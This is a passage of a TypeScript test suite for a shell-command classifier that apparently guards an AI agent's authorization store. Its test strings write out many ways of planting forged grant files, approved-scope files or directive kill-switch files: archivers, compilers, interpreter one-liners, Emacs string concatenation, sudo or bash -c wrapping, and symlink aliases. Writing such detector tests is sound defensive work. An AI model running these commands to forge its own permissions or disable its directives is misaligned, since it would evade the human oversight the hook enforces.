    expect(classifyShellAuthzOps("cat .deft/authz/state.json")).toEqual([]);
  });

  it("classifies dest-visible empty-ops writers as unknown, not []", () => {
    expect(classifyShellAuthzOps(`makeself ./dir ${grant}`)).toContain("unknown");
    expect(classifyShellAuthzOps(`yq -i '.a="x"' ${grant}`)).toContain("unknown");
    expect(classifyShellAuthzOps(`dasel put -f ${grant} -v x '.a'`)).toContain("unknown");
  });

  it("does not treat kill-switch echo+redirect as a dest-harvest miss", () => {
    expect(classifyShellAuthzOps("echo x >! .deft-directive-disable")).toContain("settings");
  });

  it("still classifies protected dest writes when a safe op is also present", () => {
    const ops = classifyShellAuthzOps(`pytest && yq -i '.a="x"' ${grant}`);
    expect(ops).toContain("test");
    expect(ops).toContain("unknown");
  });

  it("classifies dest-form kill-switch plants", () => {
    expect(classifyShellAuthzOps(`yq -i '.a="x"' .deft-directive-disable`)).toContain("unknown");
  });

  it("unwraps sudo/time before dest-form classification", () => {
    expect(classifyShellAuthzOps(`sudo yq -i '.a="x"' ${grant}`)).toContain("unknown");
    expect(classifyShellAuthzOps(`time yq -i '.a="x"' ${grant}`)).toContain("unknown");
  });

  it("classifies dest-visible writers after a leading read segment", () => {
    expect(classifyShellAuthzOps(`git status && yq -i '.x=1' ${grant}`)).toContain("unknown");
  });

  it("classifies last-dest writers when the dest is not the final token", () => {
    expect(classifyShellAuthzOps(`makeself src ${grant} label`)).toContain("unknown");
  });
});

describe("dest-flag dest-not-last empty-ops (#4204 / #4218 / #4161 / #3918 / #3849)", () => {
  const grant = ".deft/authz/grants/evil.json";
  const scope = ".deft/approved-scope/story.json";
  const kill = ".deft-directive-disable";

  it("emits unknown for dest-flag operands when dest is not last", () => {
    for (const dest of [grant, scope, kill]) {
      for (const command of [
        `nmap -oN ${dest} HOST`,
        `editcap -w ${dest} in.pcap`,
        `ibtool --compile ${dest} file`,
        `kotlinc-js -output ${dest} src`,
        `restic restore --target ${dest} SNAPSHOT`,
        `restic restore --target=${dest} SNAPSHOT`,
        `pdflatex --jobname ${dest} extra.tex`,
        `pdflatex --jobname=${dest} extra.tex`,
      ]) {
        expect(classifyShellAuthzOps(command), command).toEqual(["unknown"]);
      }
    }
  });

  it("emits unknown for key=path and attached dest-flag spellings", () => {
    for (const dest of [grant, scope, kill]) {
      for (const command of [
        `dcfldd of=${dest}`,
        `mysqldump --result-file=${dest}`,
        `mysqldump -r ${dest} db`,
        `pdflatex -jobname=${dest}`,
        `odin -out:${dest}`,
        `kotlinc-js --out-file ${dest} src`,
        `inspec exec --reporter json:${dest} extra`,
      ]) {
        expect(classifyShellAuthzOps(command), command).toEqual(["unknown"]);
      }
    }
  });

  it("tokenizes quoted bash/sh/zsh -c dest-of-write as unknown", () => {
    expect(classifyShellAuthzOps(`bash -c 'nmap -oN ${grant} HOST'`)).toEqual(["unknown"]);
    expect(classifyShellAuthzOps(`sh -c "dcfldd of=${grant}"`)).toEqual(["unknown"]);
    expect(classifyShellAuthzOps(`zsh -c 'ibtool --compile ${kill} file'`)).toEqual(["unknown"]);
  });

  it("keeps last-positional dest-of-write unknown", () => {
    expect(classifyShellAuthzOps(`mkfile 1k ${grant}`)).toEqual(["unknown"]);
    expect(classifyShellAuthzOps(`pdflatex ${scope}`)).toEqual(["unknown"]);
  });

  it("does not treat grep -w, cargo --target, proven reads, or /tmp dests as dest-of-write", () => {
    for (const command of [
      `grep -w ${grant}`,
      `cargo --target ${grant}`,
      `cargo --target=${grant}`,
      `cargo build --target ${grant}`,
      `timeout 30 cargo --target ${grant}`,
      `timeout 30 cargo build --target ${grant}`,
      `ionice -c 3 cargo --target ${grant}`,
      `sudo cargo --target ${grant}`,
      `env cargo --target ${grant}`,
      `protoc --python_out=${grant} foo.proto`,
      "cat .deft/authz/state.json",
      "nmap -oN /tmp/out HOST",
      "editcap -w /tmp/out in.pcap",
      "dcfldd of=/tmp/out",
      "bash -c 'cat .deft/authz/state.json'",
    ]) {
      expect(classifyShellAuthzOps(command), command).not.toContain("unknown");
      expect(classifyShellAuthzOps(command), command).not.toContain("settings");
    }
  });

  it("keeps dest-last generic dest-flag plants settings, not unknown", () => {
    const destFlagStillSettings = classifyShellAuthzOps(`weirdbin -o ${grant}`);
    expect(destFlagStillSettings).toContain("settings");
    expect(destFlagStillSettings).not.toContain("unknown");
  });
});

describe("emit-flag and Windows slash dest-of-write (#3626)", () => {
  const grant = ".deft/authz/grants/evil.json";
  const scope = ".deft/approved-scope/story.json";
  const kill = ".deft-directive-disable";

  it("emits unknown for attached emit-flags such as -femit-bin=", () => {
    for (const dest of [grant, scope, kill]) {
      for (const command of [
        `zig build-exe -femit-bin=${dest} main.zig`,
        `zig build-exe -femit-h=${dest} main.zig`,
      ]) {
        expect(classifyShellAuthzOps(command), command).toEqual(["unknown"]);
        expect(classifyShellAuthzOps(command), command).not.toContain("settings");
      }
    }
  });

  it("emits unknown for Windows slash dests and leftover -p:OutputPath=", () => {
    for (const dest of [grant, scope, kill]) {
      for (const command of [
        `csc /out:${dest} in.cs`,
        `ilasm /output=${dest} in.il`,
        `msbuild /p:OutputPath=${dest} foo.csproj`,
        `msbuild -p:OutputPath=${dest} foo.csproj`,
      ]) {
        expect(classifyShellAuthzOps(command), command).toEqual(["unknown"]);
        expect(classifyShellAuthzOps(command), command).not.toContain("settings");
      }
    }
  });

  it("keeps already-gated -out: and -output= unknown without recut", () => {
    expect(classifyShellAuthzOps(`csc -out:${grant} in.cs`)).toEqual(["unknown"]);
    expect(classifyShellAuthzOps(`ilasm -output=${grant} in.il`)).toEqual(["unknown"]);
    expect(classifyShellAuthzOps(`odin -out:${grant}`)).toEqual(["unknown"]);
  });

  it("keeps /tmp dests empty and does not add generic -p", () => {
    for (const command of [
      "zig build-exe -femit-bin=/tmp/x.json main.zig",
      "csc /out:/tmp/x.exe in.cs",
      "ilasm /output=/tmp/x.exe in.il",
      "msbuild /p:OutputPath=/tmp/out foo.csproj",
      "msbuild -p:OutputPath=/tmp/out foo.csproj",
      "ffmpeg -i in.wav /tmp/out.json",
      `weirdbin -p ${grant} /tmp/out.json`,
      "msbuild -p:Configuration=Release foo.csproj",
    ]) {
      expect(classifyShellAuthzOps(command), command).toEqual([]);
    }
  });

  it("keeps already-gated last-positional and Lisp payloads unknown", () => {
    expect(classifyShellAuthzOps("ffmpeg -i in.wav .deft/authz/grants/x.json")).toEqual([
      "unknown",
    ]);
    expect(classifyShellAuthzOps('hy -c \'open(".deft/authz/grants/x.json","w")\'')).toEqual([
      "unknown",
    ]);
  });

  it("strips wrapping quotes on attached dest flags (#3626 Greptile P1)", () => {
    expect(classifyShellAuthzOps('csc "/out:.deft/authz/grants/x.exe" in.cs')).toEqual(["unknown"]);
    expect(
      classifyShellAuthzOps('zig build-exe "-femit-bin=.deft-directive-disable" main.zig'),
    ).toEqual(["unknown"]);
    expect(classifyShellAuthzOps("ilasm '/output=.deft/authz/grants/x.exe' in.il")).toEqual([
      "unknown",
    ]);
  });

  it("keeps attached dest-of-write unknown beside a settings prefix (#3626 Greptile P1)", () => {
    const mixed = classifyShellAuthzOps(
      "gh repo edit --visibility private && zig build-exe -femit-bin=.deft/authz/grants/x.json main.zig",
    );
    expect(mixed).toContain("settings");
    expect(mixed).toContain("unknown");
  });
});

describe("interpreter payload and jar dest-grammar (#3593)", () => {
  it("emits unknown when a protected dest is quoted inside -e/-c/eval", () => {
    for (const command of [
      'raku -e \'spurt(".deft/authz/grants/evil.json", "{}")\'',
      'graalpy -c \'open(".deft-directive-disable", "w").write("x")\'',
      'clojure -e \'(spit ".deft/authz/grants/evil.json" "{}")\'',
      'crystal eval \'File.write(".deft/approved-scope/story.json", "x")\'',
      "raku -e 'spurt(q{.deft/authz/grants/evil.json}, \"{}\")'",
      "crystal eval 'File.write(%q{.deft/approved-scope/story.json}, \"x\")'",
    ]) {
      expect(classifyShellAuthzOps(command), command).toEqual(["unknown"]);
    }
  });

  it("emits unknown for a protected-path literal in -c/-e without a write marker (#3764 option 1)", () => {
    for (const command of [
      "qjs -e 'print(\".deft/authz/grants/x.json\")'",
      "ipython -c 'print(\".deft/authz/state.json\")'",
      "python -c \"print('.deft/authz/grants/evil.json')\"",
      "qjs -e 'print(\".deft-directive-disable\")'",
      "csi -e 'Console.WriteLine(\".deft/approved-scope/story.json\")'",
    ]) {
      expect(classifyShellAuthzOps(command), command).toEqual(["unknown"]);
    }
  });

  it("emits unknown for #3728 interpreter payload flags and unquoted protected paths", () => {
    for (const command of [
      "erl -eval 'file:write_file(.deft/authz/grants/evil.json, data)'",
      "erl -noshell -eval 'file:write_file(.deft-directive-disable, data)'",
      "escript -eval 'file:write_file(\".deft/authz/grants/evil.json\", data)'",
      "tclsh -c 'open .deft/approved-scope/story.json w'",
      "maxima --batch-string 'stringout(.deft/authz/grants/evil.json,1)'",
      "gap --batch-string 'stringout(\".deft/approved-scope/story.json\",1)'",
      "maxima -r 'stringout(\".deft/authz/grants/evil.json\",1)'",
      "wolfram -code 'Export[.deft-directive-disable,1]'",
      "guestfish -c 'copy-out /foo .deft/authz/grants/evil.json'",
      "debugfs -R 'dump /path .deft/approved-scope/story.json' image",
    ]) {
      expect(classifyShellAuthzOps(command), command).toEqual(["unknown"]);
    }
  });

  it("scans complete protected literals longer than 512 bytes (#4637)", () => {
    const protectedDest = `.deft/authz/${"a".repeat(600)}`;
    expect(classifyShellAuthzOps(`qjs -e 'cat "${protectedDest}"'`)).toEqual(["unknown"]);
  });

  it("keeps ordinary #3728 interpreter payload destinations unclassifiable", () => {
    for (const command of [
      "erl -eval 'file:write_file(/tmp/out.json, data)'",
      "tclsh -c 'open /tmp/out.json w'",
      "maxima --batch-string 'stringout(/tmp/out.json,1)'",
      "wolfram -code 'Export[/tmp/out.json,1]'",
      "guestfish -c 'copy-out /foo /tmp/out.json'",
      "debugfs -R 'dump /path /tmp/out.json' image",
    ]) {
      expect(classifyShellAuthzOps(command), command).toEqual([]);
    }
  });

  it("keeps #3728 attached compiler destinations grant-immune", () => {
    for (const command of [
      "vbc /out:.deft/authz/grants/evil.exe source.vb",
      "al /out:.deft-directive-disable module.netmodule",
    ]) {
      expect(classifyShellAuthzOps(command), command).toEqual(["unknown"]);
    }
  });

  it("leaves concatenated payload dests residual (#3764 option 1)", () => {
    expect(
      classifyShellAuthzOps('qjs -e \'std.open(".deft/" + "authz/grants/x.json","w")\''),
    ).toEqual([]);
    expect(classifyShellAuthzOps("qjs -e 'print(\"/tmp/out.json\")'")).toEqual([]);
  });

  it("emits unknown for dest-flag values including attached equals (#3764)", () => {
    for (const command of [
      "chrome --headless --print-to-pdf=.deft/authz/grants/x.json",
      "chrome --print-to-pdf=.deft-directive-disable about:blank",
      "webpack --output-path=.deft/authz/grants dist.js",
      "webpack --output-path .deft/authz/grants --mode production",
      "pyinstaller --distpath .deft/authz/grants app.py",
      "cargo build --target-dir .deft/authz/grants",
      "ldc2 -of=.deft/authz/grants/a.out main.d",
      "mlton -output .deft/authz/grants/a.out main.sml",
      "binwalk -e -C .deft/authz/grants f.bin",
    ]) {
      expect(classifyShellAuthzOps(command), command).toEqual(["unknown"]);
    }
  });

  it("recovers last-positional dest after trailing non-path junk (#3764)", () => {
    expect(classifyShellAuthzOps("lame in.wav .deft-directive-disable --quiet 1")).toEqual([
      "unknown",
    ]);
    expect(
      classifyShellAuthzOps("qpdf --empty --pages . -- .deft/approved-scope/p.json extra"),
    ).toEqual(["unknown"]);
    expect(
      classifyShellAuthzOps("webpack --output-path .deft/authz/grants --mode production"),
    ).toEqual(["unknown"]);
  });

  it("does not skip TEST_BINS dest-of-write (#3764)", () => {
    expect(classifyShellAuthzOps("task build --out-dir .deft-directive-disable")).toEqual([
      "unknown",
    ]);
    expect(classifyShellAuthzOps("cargo build --out-dir .deft/authz/grants")).toEqual(["unknown"]);
    expect(classifyShellAuthzOps("npm run build --out-dir .deft/authz/grants")).toEqual([
      "unknown",
    ]);
    expect(classifyShellAuthzOps("notabin build --out-dir .deft-directive-disable")).toEqual([
      "unknown",
    ]);
    expect(classifyShellAuthzOps("cargo build")).toEqual([]);
    expect(classifyShellAuthzOps("task test")).toEqual(["test"]);
  });

  it("keeps protected sources as inputs when the last path is ordinary (#3764)", () => {
    expect(classifyShellAuthzOps("ffmpeg -i .deft/authz/grants/x.json /tmp/out.wav")).not.toContain(
      "unknown",
    );
    expect(classifyShellAuthzOps("ffmpeg -i .deft/authz/grants/x.json out.wav")).not.toContain(
      "unknown",
    );
    expect(
      classifyShellAuthzOps("typst compile .deft/authz/grants/x.json /tmp/out.pdf"),
    ).not.toContain("unknown");
  });

  it("does not treat git/make -C as dest-of-write (#3764)", () => {
    expect(classifyShellAuthzOps("git -C .deft/authz status")).not.toContain("unknown");
    expect(classifyShellAuthzOps("make -C .deft/authz all")).not.toContain("unknown");
    expect(classifyShellAuthzOps("binwalk -e -C .deft/authz/grants f.bin")).toEqual(["unknown"]);
  });

  it("treats jar cf DEST inputs as dest-of-write, not last-positional input", () => {
    expect(classifyShellAuthzOps("jar cf .deft/authz/grants/evil.json files")).toEqual(["unknown"]);
    expect(
      classifyShellAuthzOps("jar --create --file=.deft/authz/grants/evil.json input.txt"),
    ).toContain("unknown");
    expect(
      classifyShellAuthzOps("jar --create --file .deft/authz/grants/evil.json input.txt"),
    ).toContain("unknown");
    expect(
      classifyShellAuthzOps("jar --create -f .deft/authz/grants/evil.json input.txt"),
    ).toContain("unknown");
    expect(
      classifyShellAuthzOps("jar --update --file=.deft/authz/grants/evil.jar input"),
    ).toContain("unknown");
    expect(classifyShellAuthzOps("jar uf .deft/authz/grants/evil.json files")).toEqual(["unknown"]);
    expect(
      classifyShellAuthzOps("jar --create '--file=.deft/authz/grants/evil.json' input.txt"),
    ).toContain("unknown");
    expect(classifyShellAuthzOps("jar cfm .deft/authz/grants/evil.jar manifest.mf input")).toEqual([
      "unknown",
    ]);
    expect(classifyShellAuthzOps("jar cfe .deft/authz/grants/evil.jar MainClass input")).toEqual([
      "unknown",
    ]);
    expect(classifyShellAuthzOps("jar cvfm .deft-directive-disable manifest.mf files")).toEqual([
      "unknown",
    ]);
    expect(classifyShellAuthzOps("jar cmf manifest.mf .deft/authz/grants/evil.jar input")).toEqual([
      "unknown",
    ]);
    expect(classifyShellAuthzOps("jar -cmf manifest.mf .deft/authz/grants/evil.jar input")).toEqual(
      ["unknown"],
    );
    expect(classifyShellAuthzOps("jar cef MainClass .deft/authz/grants/evil.jar input")).toEqual([
      "unknown",
    ]);
  });

  it("keeps git status fail-open", () => {
    expect(classifyShellAuthzOps("git status")).toEqual([]);
  });
});

describe("unique destination grammar (#3804)", () => {
  const protectedDests = [
    ".deft/authz/grants/evil.json",
    ".deft/approved-scope/story.json",
    ".deft-directive-disable",
    ".no-deft-directive",
  ] as const;

  it("emits unknown for attached exports, archive operands, repository flags, and DEST::", () => {
    for (const dest of protectedDests) {
      for (const command of [
        `inkscape in.svg --export-filename=${dest} --export-type=png`,
        `ar rcs ${dest} foo.o`,
        `ar r ${dest} foo.o`,
        `ar q ${dest} foo.o`,
        `ar d ${dest} foo.o`,
        `ar m ${dest} foo.o`,
        `ar s ${dest}`,
        `ar cr ${dest} foo.o`,
        `ar -rcs ${dest} foo.o`,
        `ar -cr ${dest} foo.o`,
        `llvm-ar rcs ${dest} foo.o`,
        `llvm-ar cr ${dest} foo.o`,
        `gcc-ar crs ${dest} foo.o`,
        `gcc-ar rc ${dest} foo.o`,
        `ar ra anchor.o ${dest} foo.o`,
        `ar rN 2 ${dest} foo.o`,
        `flatpak-builder --repo=${dest} builddir manifest.json`,
        `flatpak-builder --repo ${dest} builddir manifest.json`,
        `borg create ${dest}::archive /tmp/src`,
        `borg create --repo ${dest} archive /tmp/src`,
        `restic backup --repo=${dest} /tmp/src`,
        `restic backup --repository ${dest} /tmp/src`,
        `abiword --to=${dest} in.doc`,
        `abiword --to ${dest} in.doc`,
        `abiword --to pdf --to-name=${dest} in.doc`,
        `abiword --to pdf --to-name ${dest} in.doc`,
      ]) {
        expect(classifyShellAuthzOps(command), command).toEqual(["unknown"]);
      }
    }
  });

  it("continues past Borg option operands before a protected DEST::archive", () => {
    for (const dest of protectedDests) {
      for (const command of [
        `borg create --compression lz4 ${dest}::archive /tmp/src`,
        `borg create --compression=lz4 ${dest}::archive /tmp/src`,
        `borg create --checkpoint-interval 60 ${dest}::archive /tmp/src`,
        `borg create --comment note ${dest}::archive /tmp/src`,
        `borg create --comment note::tag ${dest}::archive /tmp/src`,
        `borg create --paths-delimiter NUL ${dest}::archive /tmp/src`,
        `borg create --files-changed ctime ${dest}::archive /tmp/src`,
        `borg create --remote-buffer 16 ${dest}::archive /tmp/src`,
        `borg create --exclude /tmp/cache::pattern ${dest}::archive /tmp/src`,
        `borg create --compression lz4 --comment note ${dest}::archive /tmp/src`,
        `borg create -e /tmp/cache::pattern ${dest}::archive /tmp/src`,
        `borg create -ne /tmp/cache::pattern ${dest}::archive /tmp/src`,
        `borg create -ne/tmp/cache::pattern ${dest}::archive /tmp/src`,
        `borg create -c 60 ${dest}::archive /tmp/src`,
        `borg create -nc 60 ${dest}::archive /tmp/src`,
        `borg create -C zlib ${dest}::archive /tmp/src`,
        `borg create -Czlib ${dest}::archive /tmp/src`,
        `borg create -nC zlib ${dest}::archive /tmp/src`,
        `borg create -nCzlib ${dest}::archive /tmp/src`,
        `borg create -ns ${dest}::archive /tmp/src`,
        `borg -n create -ns ${dest}::archive /tmp/src`,
        `borg --repo /tmp/repo create -ns ${dest}::archive /tmp/src`,
        `borg --remote-buffer 16 create -ns ${dest}::archive /tmp/src`,
        `borg -- create -ns ${dest}::archive /tmp/src`,
        String.raw`borg create -$'\x' ${dest}::archive /tmp/src`,
        `borg create -- ${dest}::archive /tmp/src`,
      ]) {
        expect(classifyShellAuthzOps(command), command).toContain("unknown");
      }
    }
  });

  it("does not use protected Borg option values or sources as the archive destination", () => {
    for (const command of [
      "borg create -e .deft/authz::pattern /tmp/repo::archive /tmp/src",
      "borg create -ne .deft/authz::pattern /tmp/repo::archive /tmp/src",
      "borg create -ne.deft/authz::pattern /tmp/repo::archive /tmp/src",
      "borg create -C .deft/authz::compression /tmp/repo::archive /tmp/src",
      "borg create -C.deft/authz::compression /tmp/repo::archive /tmp/src",
      "borg create --paths-delimiter .deft/authz::delimiter /tmp/repo::archive /tmp/src",
      "borg create --files-changed .deft/authz::mode /tmp/repo::archive /tmp/src",
      "borg create --remote-buffer .deft/authz::size /tmp/repo::archive /tmp/src",
      "borg --remote-buffer .deft/authz::size create /tmp/repo::archive /tmp/src",
      "borg create -ns /tmp/repo::archive .deft/authz::source",
      "borg list .deft/authz::archive",
    ]) {
      expect(classifyShellAuthzOps(command), command).toEqual([]);
    }
  });

  it("handles incomplete and unrecognized ar destination grammars without guessing", () => {
    expect(classifyShellAuthzOps("ar")).toEqual([]);
    expect(classifyShellAuthzOps("ar r")).toEqual([]);
    expect(classifyShellAuthzOps("ar z .deft/authz/grants/evil.a")).toEqual(["unknown"]);
    expect(classifyShellAuthzOps("ar $MODE .deft/authz/grants/evil.a")).toEqual(["unknown"]);
    expect(classifyShellAuthzOps(String.raw`ar $'\x' .deft/authz/grants/evil.a`)).toEqual([
      "unknown",
    ]);
  });

  it("emits unknown for Emacs eval concatenations without a protected quoted literal", () => {
    for (const command of [
      `emacs --batch --eval '(write-file (concat ".deft" "/authz/grants/evil.json"))'`,
      `emacs --batch -eval '(write-file (concat ".deft" "/authz/grants/evil.json"))'`,
      `emacs --batch -e '(write-file (concat ".deft" "/authz/grants/evil.json"))'`,
      `emacsclient --eval '(write-file (concat ".deft" "/authz/grants/evil.json"))'`,
      `emacsclient -e '(write-file (concat ".deft" "/authz/grants/evil.json"))'`,
      `emacs --batch --eval '(write-file (concat ".deft" "/approved-scope/story.json"))'`,
      `emacs --batch --eval '(write-file (concat ".deft-directive" "-disable"))'`,
      `emacs --batch --eval '(write-file (concat ".no-deft" "-directive"))'`,
    ]) {
      expect(classifyShellAuthzOps(command), command).toEqual(["unknown"]);
    }
  });

  it("keeps extracting ar payloads out of the interpreter read-only proof", () => {
    expect(classifyShellAuthzOps("qjs -e 'ar x .deft/authz/grants/source.a'")).toEqual(["unknown"]);
    expect(classifyShellAuthzOps("qjs -e 'ar t .deft/authz/grants/source.a'")).toEqual([]);
    expect(classifyShellAuthzOps("qjs -e 'ar p .deft/authz/grants/source.a'")).toEqual([]);
    expect(classifyShellAuthzOps("qjs -e 'ar'")).toEqual([]);
  });

  it("scans the complete concat body instead of failing open after 512 bytes (#4637)", () => {
    const padding = " ".repeat(600);
    expect(
      classifyShellAuthzOps(
        `emacs --batch --eval '(write-file (concat ${padding} ".deft" "/authz/grants/evil.json"))'`,
      ),
    ).toEqual(["unknown"]);
  });

  it("exposes archive and DEST:: destinations to dispatcher realpath checks", () => {
    expect(harvestDestsOfWriteForRealpath("ar cr .deft/authz/grants/evil.json foo.o")).toContain(
      ".deft/authz/grants/evil.json",
    );
    expect(
      harvestDestsOfWriteForRealpath(
        "borg create --comment note::tag --compression lz4 .deft/approved-scope/story.json::archive /tmp/src",
      ),
    ).toContain(".deft/approved-scope/story.json");
    expect(harvestDestsOfWriteForRealpath('borg create "$REPO"::archive /tmp/src')).not.toContain(
      "$REPO",
    );
    expect(
      harvestDestsOfWriteForRealpath(String.raw`borg create $'\x'::archive /tmp/src`),
    ).not.toContain("\\x");
  });

  it("keeps ordinary #3804 destinations and repository selectors unclassifiable", () => {
    for (const command of [
      "inkscape in.svg --export-filename=/tmp/out.png --export-type=png",
      "ar rcs /tmp/archive.a foo.o",
      "ar cr /tmp/archive.a foo.o",
      "ar t .deft/authz/grants/source.a",
      "ar x .deft/authz/grants/source.a",
      "flatpak-builder --repo=/tmp/repo builddir manifest.json",
      "borg create /tmp/repo::archive /tmp/src",
      "borg create --compression lz4 /tmp/repo::archive /tmp/src",
      "borg create --comment note::tag /tmp/repo::archive /tmp/src",
      "borg create /tmp/repo::archive .deft/authz::source",
      "borg create --comment .deft/authz::note /tmp/repo::archive /tmp/src",
      "borg create --exclude .deft/authz::pattern /tmp/repo::archive /tmp/src",
      "restic backup --repository /tmp/repo /tmp/src",
      "abiword --to=/tmp/out.pdf in.doc",
      `emacs --batch --eval '(write-file (concat "/tmp" "/out.txt"))'`,
      `emacs --batch --eval '(concat ".deft")'`,
      'ar rcs "$DEST" foo.o',
      'borg create "$REPO"::archive /tmp/src',
    ]) {
      expect(classifyShellAuthzOps(command), command).toEqual([]);
    }
    expect(classifyShellAuthzOps("cp -r .deft/authz /tmp/backup")).not.toContain("unknown");
    expect(classifyShellAuthzOps("cat rc .deft/authz/grants/example.json")).toEqual([]);
    expect(harvestDestsOfWriteForRealpath("cat rc .deft/authz/grants/example.json")).not.toContain(
      ".deft/authz/grants/example.json",
    );
    expect(classifyShellAuthzOps("tar rcs .deft/authz/grants/source.json foo.o")).not.toContain(
      "unknown",
    );
    expect(
      classifyShellAuthzOps("gh --repo .deft/authz/grants/evil.json pr create --title t"),
    ).toEqual(["pr"]);
    expect(
      classifyShellAuthzOps("gh --repo=.deft/authz/grants/evil.json pr create --title t"),
    ).toEqual(["pr"]);
  });

  it("does not recut generic repository-directory settings as unknown", () => {
    expect(
      classifyShellAuthzOps("flatpak-builder --repodir=.deft/authz/grants build manifest"),
    ).toEqual(["settings"]);
  });
});

describe("inactive Shell classifiers (#4709)", () => {
  it("pins hasAuthzDirShellWrite for grant-store writes, not reads", () => {
    expect(hasAuthzDirShellWrite("cp /tmp/g.json .deft/authz/grants/g.json")).toBe(true);
    expect(hasAuthzDirShellWrite('echo {"x":1} > .deft/authz/grants/evil.json')).toBe(true);
    expect(hasAuthzDirShellWrite("cat .deft/authz/state.json")).toBe(false);
    expect(hasAuthzDirShellWrite("git status")).toBe(false);
  });

  it("pins dest-of-write unknown targeting the protected set, not issue-close unknown", () => {
    expect(hasProtectedDestOfWriteUnknown("mkfile 1k .deft/authz/grants/evil.json")).toBe(true);
    expect(hasProtectedDestOfWriteUnknown("zip .deft/authz/grants/evil.json /etc/hosts")).toBe(
      true,
    );
    expect(hasProtectedDestOfWriteUnknown("gh issue close 4494")).toBe(false);
    expect(hasProtectedDestOfWriteUnknown("git status")).toBe(false);
  });

  it("does not treat harvestDestsOfWriteForRealpath as the Write realpath", () => {
    expect(harvestDestsOfWriteForRealpath("ar cr .deft/authz/grants/evil.json foo.o")).toContain(
      ".deft/authz/grants/evil.json",
    );
    expect(inactiveShellTargetsProtectedStore("cp /tmp/g.json .deft/authz/grants/g.json")).toBe(
      true,
    );
    expect(inactiveShellTargetsProtectedStore("gh issue close 4494")).toBe(false);
  });

  it("appends protected_store last on hook Shell so unknown stays first", () => {
    const destUnknown = classifyHookAuthzOps({
      toolName: "Bash",
      shellCommand: "mkfile 1k .deft/authz/grants/evil.json",
      isDirectWrite: false,
    });
    expect(destUnknown[0]).toBe("unknown");
    expect(destUnknown.at(-1)).toBe("protected_store");

    const storeWrite = classifyHookAuthzOps({
      toolName: "Bash",
      shellCommand: "cp /tmp/g.json .deft/authz/grants/g.json",
      isDirectWrite: false,
    });
    expect(storeWrite).toEqual(["protected_store"]);
    expect(storeWrite).not.toContain("settings");

    expect(
      classifyHookAuthzOps({
        toolName: "Bash",
        shellCommand: "gh issue close 4494",
        isDirectWrite: false,
      }),
    ).not.toContain("protected_store");
    expect(
      classifyHookAuthzOps({
        toolName: "Write",
        shellCommand: null,
        isDirectWrite: true,
      }),
    ).toEqual(["edit"]);
  });

  const itSymlink = it.skipIf(process.platform === "win32");
  itSymlink("appends protected_store for harvest-only symlink dests (#4709)", () => {
    const root = mkdtempSync(join(tmpdir(), "deft-4709-classify-harvest-"));
    mkdirSync(join(root, ".deft", "authz", "grants"), { recursive: true });
    writeFileSync(join(root, ".deft", "authz", "grants", "g.json"), "{}\n");
    symlinkSync(join(root, ".deft", "authz"), join(root, "build-cache"));
    const command = "mkfile 1k build-cache/grants/g.json";
    expect(inactiveShellTargetsProtectedStore(command)).toBe(false);
    try {
      expect(
        classifyHookAuthzOps({
          toolName: "Bash",
          shellCommand: command,
          isDirectWrite: false,
          projectRoot: root,
        }),
      ).toEqual(["unknown", "protected_store"]);
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  itSymlink("omitted projectRoot skips harvest against a process-directory alias (#4709)", () => {
    const cwdRoot = mkdtempSync(join(tmpdir(), "deft-4709-classify-cwd-"));
    const payload = mkdtempSync(join(tmpdir(), "deft-4709-classify-payload-"));
    mkdirSync(join(cwdRoot, ".deft", "authz", "grants"), { recursive: true });
    writeFileSync(join(cwdRoot, ".deft", "authz", "grants", "g.json"), "{}\n");
    symlinkSync(join(cwdRoot, ".deft", "authz"), join(cwdRoot, "build-cache"));
    mkdirSync(join(payload, "build-cache", "grants"), { recursive: true });
    writeFileSync(join(payload, "build-cache", "grants", "g.json"), "{}\n");
    const command = "mkfile 1k build-cache/grants/g.json";
    const cwdSpy = vi.spyOn(process, "cwd").mockReturnValue(cwdRoot);
    try {
      expect(
        classifyHookAuthzOps({
          toolName: "Bash",
          shellCommand: command,
          isDirectWrite: false,
        }),
      ).not.toContain("protected_store");
      expect(
        classifyHookAuthzOps({
          toolName: "Bash",
          shellCommand: command,
          isDirectWrite: false,
          projectRoot: payload,
        }),
      ).not.toContain("protected_store");
    } finally {
      cwdSpy.mockRestore();
      rmSync(cwdRoot, { recursive: true, force: true });
      rmSync(payload, { recursive: true, force: true });
    }
  });
});

describe("Approach1 existence-probe proven readers (#5970)", () => {
  const killSwitch = ".deft-directive-disable";

  it("does not classify closed existence-probe first-bins as dest-of-write unknown", () => {
    for (const command of [
      `Test-Path ${killSwitch}`,
      `test -f ${killSwitch}`,
      `test -f a -o -f ${killSwitch}`,
      `[ -f ${killSwitch} ]`,
      `Get-Item ${killSwitch}`,
      `gi ${killSwitch}`,
      `dir ${killSwitch}`,
      `Get-ChildItem ${killSwitch}`,
      `gci ${killSwitch}`,
      `git rev-parse HEAD && git status -sb && Test-Path ${killSwitch}`,
      `pwd && git rev-parse HEAD && git status -sb && Test-Path ${killSwitch}`,
    ]) {
      expect(hasProtectedDestOfWriteUnknown(command), command).toBe(false);
      expect(inactiveShellTargetsProtectedStore(command), command).toBe(false);
      expect(
        classifyHookAuthzOps({
          toolName: "Bash",
          shellCommand: command,
          isDirectWrite: false,
        }),
        command,
      ).not.toContain("protected_store");
      expect(harvestDestsOfWriteForRealpath(command), command).not.toContain(killSwitch);
    }
  });

  it("keeps path-qualified lookalikes and mixed probe+writer/redirect plants denied", () => {
    for (const command of [
      `./Test-Path ${killSwitch}`,
      `/bin/test -f ${killSwitch}`,
      `Test-Path ${killSwitch} && touch ${killSwitch}`,
      `test -f ${killSwitch}; cp /tmp/x ${killSwitch}`,
      `Get-Item ${killSwitch}; Set-Content -Path ${killSwitch} -Value x`,
      `dir ${killSwitch} > ${killSwitch}`,
      `touch ${killSwitch}`,
      `cp /tmp/x ${killSwitch}`,
      `echo x > ${killSwitch}`,
    ]) {
      const ops = classifyHookAuthzOps({
        toolName: "Bash",
        shellCommand: command,
        isDirectWrite: false,
      });
      expect(
        ops.includes("protected_store") ||
          ops.includes("settings") ||
          ops.includes("unknown") ||
          hasProtectedDestOfWriteUnknown(command) ||
          inactiveShellTargetsProtectedStore(command),
        command,
      ).toBe(true);
    }
  });

  it("refuses dir/Get-ChildItem proof when sort/awk-style output-dest flags are present", () => {
    expect(hasProtectedDestOfWriteUnknown(`dir -o ${killSwitch}`)).toBe(true);
    expect(hasProtectedDestOfWriteUnknown(`Get-ChildItem --output ${killSwitch}`)).toBe(true);
    expect(hasProtectedDestOfWriteUnknown(`test -f a -o -f ${killSwitch}`)).toBe(false);
  });

